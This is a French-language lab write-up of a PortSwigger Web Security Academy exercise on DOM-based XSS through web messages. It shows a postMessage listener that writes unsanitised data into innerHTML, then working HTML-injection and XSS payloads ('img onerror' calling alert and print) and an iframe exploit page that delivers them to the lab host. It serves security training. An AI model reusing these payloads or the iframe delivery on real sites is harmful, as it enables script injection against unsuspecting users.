---
icon: code
---

# XSS DOM via Web Messages

### DOM XSS using web messages

{% embed url="https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages" %}

Exploiter une vulnérabilité de type DOM XSS basée sur les messages web (`postMessage`) pour provoquer l’appel de la fonction `print()` sur la page cible en envoyant une charge via le serveur d’exploit.

#### Comportement observé (code source)

La page écoute les messages postés et injecte directement le contenu reçu dans l’élément `#ads` sans désinfection :

<pre class="language-html"><code class="lang-html"><strong>&#x3C;script>
</strong>   window.addEventListener('message', function(e) {
   document.getElementById('ads').innerHTML = e.data;
   })
&#x3C;/script>
</code></pre>

Cela signifie que tout `e.data` reçu sera rendu comme HTML dans `#ads`, ouvrant la porte à une XSS DOM si un attaquant peut poster un message contrôlé.

<figure><img src="../../.gitbook/assets/image (3070).png" alt=""><figcaption></figcaption></figure>

#### Tests interactifs (console)

Exemples de messages envoyés depuis la console du parent / d’un iframe pour vérifier le comportement :

* message texte simple

```javascript
window.parent.postMessage('This is a test'); 
```

<figure><img src="../../.gitbook/assets/image (3071).png" alt=""><figcaption></figcaption></figure>

* injection HTML

```javascript
window.parent.postMessage('<h1>hello</h1>'); 
```

<figure><img src="../../.gitbook/assets/image (3072).png" alt="" width="490"><figcaption></figcaption></figure>

* test d’alerte (XSS)

```jsx
window.parent.postMessage("<img src='0' onerror=alert(0)>"); 
```

<figure><img src="../../.gitbook/assets/image (3073).png" alt=""><figcaption></figcaption></figure>

* provoquer `print()` (objectif du labo)

```javascript
window.parent.postMessage("<img src='0' onerror=print()>"); 
```

<figure><img src="../../.gitbook/assets/image (3074).png" alt=""><figcaption></figcaption></figure>

#### Exploit par iframe (serveur d’exploit)

Exemple d’HTML hébergé sur votre serveur d’exploit qui charge la page cible dans un iframe puis poste la charge utile au chargement de l’iframe :

```mathml
<iframe
  width="600"
  height="600"
  src="https://0a2300d804f6c0f7810084f10093007d.web-security-academy.net/"
  onload="this.contentWindow.postMessage('This is a test', '*');">
</iframe>
```

<figure><img src="../../.gitbook/assets/image (3075).png" alt=""><figcaption></figcaption></figure>

Pour déclencher `print()` sur la page cible, envoyer la charge utile contenant l’élément `img` avec `onerror=print()` :

```html
<iframe
  width="600"
  height="600"
  src="https://0a2300d804f6c0f7810084f10093007d.web-security-academy.net/"
  onload="this.contentWindow.postMessage('<img src=0 onerror=print()>', '*');">
</iframe>
```

<figure><img src="../../.gitbook/assets/image (3076).png" alt="" width="563"><figcaption></figcaption></figure>
